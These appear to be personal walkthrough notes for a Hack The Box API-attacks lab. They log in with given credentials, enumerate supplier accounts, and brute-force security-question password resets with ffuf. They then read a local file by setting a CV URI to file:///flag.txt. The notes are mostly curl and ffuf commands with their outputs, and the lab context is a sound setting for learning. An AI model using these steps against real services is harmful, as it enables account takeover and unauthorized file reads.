https://nalchhen.com/posts/cwes-api-attacks/

For some reason web is not even accesible.

154.57.164.70:34342/swagger  -> For it to work.

 ==🟣Credentials associated with the `pentestercompany.com` domain represent supplier accounts, while those with `hackthebox.com` are identified as customer accounts.==

So we are given:
htbpentester@hackthebox.com
HTBPentester
That means we are customer.
```
{ "customer": { "id": "3d6b5aba-302b-4c50-a90a-088307d0b637", "name": "HTBPentester", "email": "htbpentester@hackthebox.com", "phoneNumber": "+44 9999 999999", "birthDate": "1997-06-21" } }
```

First step I will do it log in as customer and get my JWT Token. Use that token to auth myself.

```
curl -X 'POST' \ 'http://154.57.164.70:34342/api/v2/authentication/customers/sign-in' \ -H 'accept: application/json' \ -H 'Content-Type: application/json' \ -d '{ "Email": "htbpentester@hackthebox.com", "Password": "HTBPentester" }'
```

```
{ "jwt": "eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6Imh0YnBlbnRlc3RlckBoYWNrdGhlYm94LmNvbSIsImh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd3MvMjAwOC8wNi9pZGVudGl0eS9jbGFpbXMvcm9sZSI6WyJTdXBwbGllcnNfR2V0IiwiU3VwcGxpZXJzX0dldEFsbCJdLCJleHAiOjE3OTc0OTU1MzYsImlzcyI6Imh0dHA6Ly9hcGkuaW5sYW5lZnJlaWdodC5odGIiLCJhdWQiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIn0.hCxRNuyfR0ncjdXoZlvdgGsZBF90xzLZTuL-29WYfzjLs87ZEIO3C8HIYNb_4rzKQe7SBSxD4w9CQD5Ry0l3NA" }
```


Current Roles:
```json
{
  "roles": [
    "Suppliers_Get",
    "Suppliers_GetAll"
  ]
}
But also 
GET ALL PRODUCTS
```

![[Pasted image 20261216235527.png]]
This returned me alot of results each one was formatted as: id, CompanyID, name, email, securityQuestions, professionalCVURL. 
But upon filtering I found some results that were different from others.
```
   {
      "id": "eac0c347-12e0-4435-b902-c7e22e3c9dd5",
      "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
      "name": "Patrick Howard",
      "email": "P.Howard1536@globalsolutions.com",
      "securityQuestion": "What is your favorite color?",
      "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
    },
    {
      "id": "b87017cd-c720-43a3-acbe-46bfbfd6e4aa",
      "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
      "name": "Luca Walker",
      "email": "L.Walker1872@globalsolutions.com",
      "securityQuestion": "What is your favorite color?",
      "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
    },
    {
      "id": "fafebea0-8894-4744-b7de-6c66d5749740",
      "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
      "name": "Tucker Harris",
      "email": "T.Harris1814@globalsolutions.com",
      "securityQuestion": "What is your favorite color?",
      "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
    },
    {
      "id": "36f17195-395f-443e-93a4-8ceee81c6106",
      "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
      "name": "Brandon Rogers",
      "email": "B.Rogers1535@globalsolutions.com",
      "securityQuestion": "What is your favorite color?",
      "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
    },
    {
      "id": "73ff2040-8d86-4932-bd3f-6441d648dcca",
      "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
      "name": "Mason Alexander",
      "email": "M.Alexander1650@globalsolutions.com",
      "securityQuestion": "What is your favorite color?",
      "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
    },
    {
```

So I thought why not try to guess the fav color and get into the system.

```
ffuf -w emails.txt:EMAIL -w colors.txt:COLOR   -mode clusterbomb   -X POST   -u http://154.57.164.70:34342/api/v2/authentication/suppliers/passwords/resets/security-question-answers   -H "Content-Type: application/json"   -d '{"SupplierEmail": "EMAIL", "SecurityQuestionAnswer": "COLOR", "NewPassword": "abc12345"}'   -fr '"successStatus":false'   -fs 23
```
![[Pasted image 20261217003430.png]]

Then 
```
curl -X 'POST' \
  'http://154.57.164.70:34342/api/v2/authentication/suppliers/sign-in' \
  -H 'accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{
  "Email": "B.Rogers1535@globalsolutions.com",
  "Password": "abc12345"
}'

{
  "jwt": "eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6IkIuUm9nZXJzMTUzNUBnbG9iYWxzb2x1dGlvbnMuY29tIiwiZXhwIjoxNzk3NDk4Mzk1LCJpc3MiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIiwiYXVkIjoiaHR0cDovL2FwaS5pbmxhbmVmcmVpZ2h0Lmh0YiJ9.iol62uCVmy1ckO3opXGchv65Jo9nRShrofQKrsADefQRWWrP8oh6CrqepC6UD3Tgmx6QBqB6zQ9KiHp_Oo7bjg"
}
```


/api/v2/supplier-companies/current-user
```json
{
  "supplierCompany": {
    "id": "f9e58492-b594-4d82-a4de-16e4f230fce1",
    "name": "Global Solutions",
    "email": "supplier@globalsolutions.com"
  }
}
```

/api/v2/supplliers/current-user/cv
![[Pasted image 20261217012413.png]]
file:///app/wwwroot/SupplierCVs/cv.pdf


{
  "SecurityQuestion": "What is your favorite color?",
  "SecurityQuestionAnswer": "rust",
  "ProfessionalCVPDFFileURI": "file:///flag.txt",
  "PhoneNumber": "string",
  "Password": "P@ssword1234"
}